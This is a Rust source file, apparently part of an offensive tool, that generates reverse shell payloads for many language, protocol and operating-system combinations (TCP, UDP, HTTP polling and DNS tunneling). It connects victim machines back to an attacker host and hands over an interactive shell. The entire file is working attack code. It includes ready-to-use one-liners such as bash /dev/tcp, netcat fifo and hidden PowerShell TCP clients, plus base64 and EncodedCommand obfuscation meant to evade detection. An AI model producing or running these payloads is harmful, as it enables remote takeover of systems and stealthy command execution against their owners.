//! Reverse shell payload generators for all protocol/language/OS combinations.

use crate::{ShellLang, ShellType, TargetOS};
use rand::Rng;

/// Generate a reverse shell payload string for the given configuration.
pub fn generate(
    shell_type: &ShellType,
    os: &TargetOS,
    lang: &ShellLang,
    host: &str,
    port: u16,
    obfuscate: bool,
) -> String {
    let payload = match shell_type {
        ShellType::Tcp => gen_tcp(os, lang, host, port),
        ShellType::Udp => gen_udp(os, lang, host, port),
        ShellType::Http => gen_http(os, lang, host, port),
        ShellType::Dns => gen_dns(os, lang, host, port),
    };

    if obfuscate {
        apply_obfuscation(&payload, lang)
    } else {
        payload
    }
}

// ---------------------------------------------------------------------------
// TCP shells
// ---------------------------------------------------------------------------

fn gen_tcp(os: &TargetOS, lang: &ShellLang, host: &str, port: u16) -> String {
    match (os, lang) {
        // -- Bash --
        (TargetOS::Linux | TargetOS::Macos, ShellLang::Bash) => {
            format!(
                "bash -i >& /dev/tcp/{host}/{port} 0>&1"
            )
        }

        // -- Python (cross-platform) --
        (_, ShellLang::Python) => {
            let shell = match os {
                TargetOS::Windows => r#"subprocess.call(["cmd.exe"])"#,
                _ => r#"pty.spawn("/bin/sh")"#,
            };
            let imports = match os {
                TargetOS::Windows => "import socket,subprocess,os",
                _ => "import socket,subprocess,os,pty",
            };
            format!(
                r#"python3 -c '{imports};s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{host}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);{shell}'"#
            )
        }

        // -- PowerShell (Windows) --
        (TargetOS::Windows, ShellLang::Powershell) => {
            format!(
                r#"powershell -NoP -NonI -W Hidden -Exec Bypass -C "$c=New-Object System.Net.Sockets.TCPClient('{host}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$r=$o+'PS '+(pwd).Path+'> ';$t=([text.encoding]::ASCII).GetBytes($r);$s.Write($t,0,$t.Length);$s.Flush()}};$c.Close()""#
            )
        }

        // -- Perl --
        (TargetOS::Linux | TargetOS::Macos, ShellLang::Perl) => {
            format!(
                r#"perl -e 'use Socket;$i="{host}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}};'"#
            )
        }

        // -- Ruby --
        (TargetOS::Linux | TargetOS::Macos, ShellLang::Ruby) => {
            format!(
                r#"ruby -rsocket -e 'f=TCPSocket.open("{host}",{port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'"#
            )
        }

        // -- Netcat --
        (TargetOS::Linux | TargetOS::Macos, ShellLang::Netcat) => {
            format!("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {host} {port} >/tmp/f")
        }

        // -- PHP --
        (_, ShellLang::Php) => {
            let shell = match os {
                TargetOS::Windows => "cmd.exe",
                _ => "/bin/sh -i",
            };
            format!(
                r#"php -r '$s=fsockopen("{host}",{port});$p=proc_open("{shell}",array(0=>$s,1=>$s,2=>$s),$pipes);'"#
            )
        }

        // -- Lua --
        (TargetOS::Linux | TargetOS::Macos, ShellLang::Lua) => {
            format!(
                r#"lua -e 'local s=require("socket");local t=assert(s.tcp());t:connect("{host}",{port});while true do local r,x=t:receive();local f=assert(io.popen(r,"r"));local b=assert(f:read("*a"));t:send(b);end;f:close();t:close();'"#
            )
        }

        // -- Rust source --
        (_, ShellLang::Rustlang) => {
            let shell = match os {
                TargetOS::Windows => r#"Command::new("cmd.exe")"#,
                _ => r#"Command::new("/bin/sh").arg("-i")"#,
            };
            format!(
                r#"// Compile: rustc shell.rs -o shell && ./shell
use std::net::TcpStream;
use std::os::unix::io::{{AsRawFd, FromRawFd}};
use std::process::{{Command, Stdio}};

fn main() {{
    let s = TcpStream::connect("{host}:{port}").unwrap();
    let fd = s.as_raw_fd();
    {shell}
        .stdin(unsafe {{ Stdio::from_raw_fd(fd) }})
        .stdout(unsafe {{ Stdio::from_raw_fd(fd) }})
        .stderr(unsafe {{ Stdio::from_raw_fd(fd) }})
        .spawn()
        .unwrap()
        .wait()
        .unwrap();
}}"#
            )
        }

        // Unsupported combos
        _ => format!(
            "# Unsupported combination: {} + {} on {}\n# Try a different --lang or --os",
            "tcp", lang, os
        ),
    }
}

// ---------------------------------------------------------------------------
// UDP shells
// ---------------------------------------------------------------------------

fn gen_udp(os: &TargetOS, lang: &ShellLang, host: &str, port: u16) -> String {
    match (os, lang) {
        (TargetOS::Linux | TargetOS::Macos, ShellLang::Bash) => {
            format!(
                "sh -i >& /dev/udp/{host}/{port} 0>&1"
            )
        }

        (_, ShellLang::Python) => {
            let shell = match os {
                TargetOS::Windows => r#"subprocess.call(["cmd.exe"])"#,
                _ => r#"pty.spawn("/bin/sh")"#,
            };
            let imports = match os {
                TargetOS::Windows => "import socket,subprocess,os",
                _ => "import socket,subprocess,os,pty",
            };
            format!(
                r#"python3 -c '{imports};s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);s.connect(("{host}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);{shell}'"#
            )
        }

        (TargetOS::Windows, ShellLang::Powershell) => {
            format!(
                r#"powershell -NoP -W Hidden -C "$u=New-Object System.Net.Sockets.UdpClient('{host}',{port});$e=New-Object System.Text.ASCIIEncoding;while($true){{$ep=New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Any,0);$d=$u.Receive([ref]$ep);$cmd=$e.GetString($d);$o=(iex $cmd 2>&1|Out-String);$b=$e.GetBytes($o);$u.Send($b,$b.Length)}}""#
            )
        }

        (TargetOS::Linux | TargetOS::Macos, ShellLang::Netcat) => {
            format!("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -u {host} {port} >/tmp/f")
        }

        (_, ShellLang::Php) => {
            format!(
                "php -r '$s=fsockopen(\"udp://{host}\",{port});while(!feof($s)){{$cmd=fgets($s);$o=shell_exec($cmd);fwrite($s,$o);}}'"
            )
        }

        _ => format!(
            "# Unsupported combination: udp + {} on {}\n# UDP shells have limited language support — try bash, python, powershell, netcat, or php",
            lang, os
        ),
    }
}

// ---------------------------------------------------------------------------
// HTTP/S reverse shells (polling-based)
// ---------------------------------------------------------------------------

fn gen_http(os: &TargetOS, lang: &ShellLang, host: &str, port: u16) -> String {
    match (os, lang) {
        (_, ShellLang::Python) => {
            let shell = match os {
                TargetOS::Windows => "cmd.exe /c",
                _ => "/bin/sh -c",
            };
            format!(
                r#"python3 -c '
import urllib.request, subprocess, time, base64
while True:
    try:
        r = urllib.request.urlopen("http://{host}:{port}/cmd")
        cmd = base64.b64decode(r.read()).decode()
        if cmd.strip() == "exit": break
        o = subprocess.getoutput("{shell} " + cmd)
        urllib.request.urlopen(
            urllib.request.Request(
                "http://{host}:{port}/out",
                data=base64.b64encode(o.encode())
            )
        )
    except: pass
    time.sleep(2)
'"#
            )
        }

        (TargetOS::Windows, ShellLang::Powershell) => {
            format!(
                r#"powershell -NoP -W Hidden -C "while($true){{try{{$r=Invoke-WebRequest -Uri 'http://{host}:{port}/cmd' -UseBasicParsing;$cmd=[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($r.Content));if($cmd -eq 'exit'){{break}};$o=(iex $cmd 2>&1|Out-String);Invoke-WebRequest -Uri 'http://{host}:{port}/out' -Method POST -Body ([System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($o))) -UseBasicParsing}}catch{{}};Start-Sleep -Seconds 2}}""#
            )
        }

        (_, ShellLang::Php) => {
            format!(
                r#"php -r 'while(true){{$c=@file_get_contents("http://{host}:{port}/cmd");if($c===false){{sleep(2);continue;}}$cmd=base64_decode($c);if(trim($cmd)=="exit")break;$o=shell_exec($cmd);@file_get_contents("http://{host}:{port}/out",false,stream_context_create(["http"=>["method"=>"POST","content"=>base64_encode($o)]]));sleep(2);}}'"#
            )
        }

        (TargetOS::Linux | TargetOS::Macos, ShellLang::Bash) => {
            format!(
                r#"while true; do cmd=$(curl -s http://{host}:{port}/cmd | base64 -d); [ "$cmd" = "exit" ] && break; out=$(eval "$cmd" 2>&1); curl -s -X POST -d "$(echo "$out" | base64)" http://{host}:{port}/out; sleep 2; done"#
            )
        }

        _ => format!(
            "# Unsupported combination: http + {} on {}\n# HTTP shells support: bash, python, powershell, php",
            lang, os
        ),
    }
}

// ---------------------------------------------------------------------------
// DNS tunneling stubs
// ---------------------------------------------------------------------------

fn gen_dns(os: &TargetOS, lang: &ShellLang, host: &str, port: u16) -> String {
    match (os, lang) {
        (_, ShellLang::Python) => {
            format!(
                r#"python3 -c '
# DNS Tunneling Stub — requires a DNS server at {host}:{port}
# Data is encoded as subdomains: <hex-chunk>.data.{host}
import socket, subprocess, binascii, time

DNS_SERVER = "{host}"
DNS_PORT = {port}
DOMAIN = "data.{host}"

def dns_send(data):
    chunks = [binascii.hexlify(data[i:i+30]).decode() for i in range(0, len(data), 30)]
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    for chunk in chunks:
        qname = chunk + "." + DOMAIN
        # Minimal DNS query (A record)
        pkt = b"\xaa\xbb\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        for label in qname.split("."):
            pkt += bytes([len(label)]) + label.encode()
        pkt += b"\x00\x00\x01\x00\x01"
        s.sendto(pkt, (DNS_SERVER, DNS_PORT))
        time.sleep(0.1)
    s.close()

def dns_recv():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(5)
    qname = "poll." + DOMAIN
    pkt = b"\xaa\xbb\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
    for label in qname.split("."):
        pkt += bytes([len(label)]) + label.encode()
    pkt += b"\x00\x00\x10\x00\x01"  # TXT record
    s.sendto(pkt, (DNS_SERVER, DNS_PORT))
    try:
        resp, _ = s.recvfrom(4096)
        return resp
    except: return b""
    finally: s.close()

while True:
    resp = dns_recv()
    if resp:
        try:
            cmd = resp.decode(errors="ignore")
            if "exit" in cmd: break
            out = subprocess.getoutput(cmd)
            dns_send(out.encode())
        except: pass
    time.sleep(3)
'"#
            )
        }

        (TargetOS::Windows, ShellLang::Powershell) => {
            format!(
                r#"# DNS Tunneling Stub (PowerShell) — requires custom DNS server at {host}:{port}
# Commands received via TXT records, output exfiltrated via subdomain queries
powershell -NoP -W Hidden -C "while($true){{try{{$r=Resolve-DnsName -Name 'cmd.data.{host}' -Type TXT -Server {host} -DnsOnly;$cmd=$r.Strings;if($cmd -eq 'exit'){{break}};$o=(iex $cmd 2>&1|Out-String);$hex=[System.BitConverter]::ToString([System.Text.Encoding]::UTF8.GetBytes($o)).Replace('-','');$chunks=$hex -split '(.{{60}})' | Where-Object {{$_}};foreach($c in $chunks){{Resolve-DnsName -Name ($c+'.out.data.{host}') -Server {host} -DnsOnly -ErrorAction SilentlyContinue}}}}catch{{}};Start-Sleep -Seconds 3}}""#
            )
        }

        _ => format!(
            "# DNS tunneling stubs currently support: python, powershell\n# DNS tunnel server must run on {host}:{port}\n# Use --lang python or --lang powershell",
        ),
    }
}

// ---------------------------------------------------------------------------
// Obfuscation
// ---------------------------------------------------------------------------

fn apply_obfuscation(payload: &str, lang: &ShellLang) -> String {
    match lang {
        ShellLang::Powershell => obfuscate_powershell(payload),
        ShellLang::Bash => obfuscate_bash(payload),
        ShellLang::Python => obfuscate_python(payload),
        _ => {
            // Generic: base64 + variable substitution wrapper
            let b64 = base64::Engine::encode(
                &base64::engine::general_purpose::STANDARD,
                payload.as_bytes(),
            );
            format!("# Obfuscated payload (base64-wrapped)\necho '{}' | base64 -d | sh", b64)
        }
    }
}

fn obfuscate_powershell(payload: &str) -> String {
    // Encode as UTF-16LE base64 (PowerShell -EncodedCommand format)
    let utf16: Vec<u8> = payload
        .encode_utf16()
        .flat_map(|c| c.to_le_bytes())
        .collect();
    let b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &utf16);
    format!("powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {}", b64)
}

fn obfuscate_bash(payload: &str) -> String {
    let b64 = base64::Engine::encode(
        &base64::engine::general_purpose::STANDARD,
        payload.as_bytes(),
    );
    // Variable-name randomization
    let mut rng = rand::thread_rng();
    let var: String = (0..8)
        .map(|_| (b'a' + rng.gen_range(0..26)) as char)
        .collect();
    format!(
        "{}=$(echo '{}' | base64 -d) && eval ${}",
        var, b64, var
    )
}

fn obfuscate_python(payload: &str) -> String {
    let b64 = base64::Engine::encode(
        &base64::engine::general_purpose::STANDARD,
        payload.as_bytes(),
    );
    format!(
        r#"python3 -c "import base64;exec(base64.b64decode('{}').decode())""#,
        b64
    )
}
